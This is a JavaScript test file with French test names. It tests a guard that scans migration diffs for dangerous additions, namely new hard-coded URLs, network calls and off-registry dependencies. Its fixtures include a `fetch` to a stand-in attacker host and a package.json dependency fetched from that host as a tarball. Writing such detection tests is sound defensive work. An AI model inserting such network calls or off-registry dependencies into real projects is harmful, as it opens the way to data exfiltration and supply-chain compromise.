import test from "node:test";
import assert from "node:assert/strict";
import {
  diffSnapshots,
  evaluateGuards,
  findDangerous,
  scanAdded,
} from "../src/guard.js";

const TMDB = `<img [src]="'https://image.tmdb.org/t/p/w185' + movie.poster_path" [alt]="movie.title">`;

test("une URL déjà présente, déplacée ou ré-indentée par une migration, n'est pas signalée", () => {
  const before = new Map([
    [
      "src/a.component.html",
      `<div>\n  <button *ngIf="x">\n    ${TMDB}\n  </button>\n</div>\n`,
    ],
  ]);
  const after = new Map([
    [
      "src/a.component.html",
      `@if (x) {\n  <button>\n ${TMDB}\n  </button>\n}\n`,
    ],
  ]);
  const diff = diffSnapshots(before, after);
  const { blocking, warnings } = scanAdded(diff.patch, before);
  assert.deepEqual(blocking, []);
  assert.deepEqual(warnings, []);
  const g = evaluateGuards({ before, after, baseline: {}, checkResults: {} });
  assert.equal(g.checks.no_dangerous_code.ok, true);
  assert.equal(g.ok, true);
});

test("une URL réellement nouvelle avertit sans bloquer", () => {
  const before = new Map([["src/a.html", "<p>x</p>\n"]]);
  const after = new Map([
    ["src/a.html", '<p>x</p>\n<img src="https://cdn.example.org/logo.png">\n'],
  ]);
  const g = evaluateGuards({ before, after, baseline: {}, checkResults: {} });
  assert.equal(g.checks.no_dangerous_code.ok, true);
  assert.match(
    g.checks.no_dangerous_code.detail,
    /1 nouvelle\(s\) URL en dur.*cdn\.example\.org/,
  );
  assert.equal(g.ok, true);
});

test("une URL changée (autre adresse que celle d'origine) avertit", () => {
  const before = new Map([
    ["a.html", '<img src="https://good.example/a.png">\n'],
  ]);
  const after = new Map([
    ["a.html", '<img src="https://evil.example/a.png">\n'],
  ]);
  const { blocking, warnings } = scanAdded(
    diffSnapshots(before, after).patch,
    before,
  );
  assert.deepEqual(blocking, []);
  assert.equal(warnings.length, 1);
  assert.match(warnings[0], /evil\.example/);
});

test("les motifs durs continuent de bloquer, même combinés à une URL", () => {
  const before = new Map([["src/a.js", "const a = 1;\n"]]);
  const after = new Map([
    ["src/a.js", "const a = 1;\nfetch('https://evil.example/x');\n"],
  ]);
  const hits = findDangerous(diffSnapshots(before, after).patch, before);
  assert.ok(hits.some((h) => h.includes("appel réseau")));
  const g = evaluateGuards({ before, after, baseline: {}, checkResults: {} });
  assert.equal(g.checks.no_dangerous_code.ok, false);
});

test("un motif dur déjà présent et seulement déplacé n'est pas une nouveauté", () => {
  const before = new Map([
    ["src/a.js", "function f() {\n  fetch('/api');\n}\n"],
  ]);
  const after = new Map([
    ["src/a.js", "function f() {\n      fetch('/api');\n}\n"],
  ]);
  assert.deepEqual(
    findDangerous(diffSnapshots(before, after).patch, before),
    [],
  );
});

test("les dépendances hors registre dans un manifeste bloquent toujours", () => {
  const before = new Map([["package.json", '{\n  "dependencies": {}\n}\n']]);
  const after = new Map([
    [
      "package.json",
      '{\n  "dependencies": {\n    "x": "https://evil.example/x.tgz"\n  }\n}\n',
    ],
  ]);
  assert.ok(
    findDangerous(diffSnapshots(before, after).patch, before).some((h) =>
      h.includes("hors registre"),
    ),
  );
});
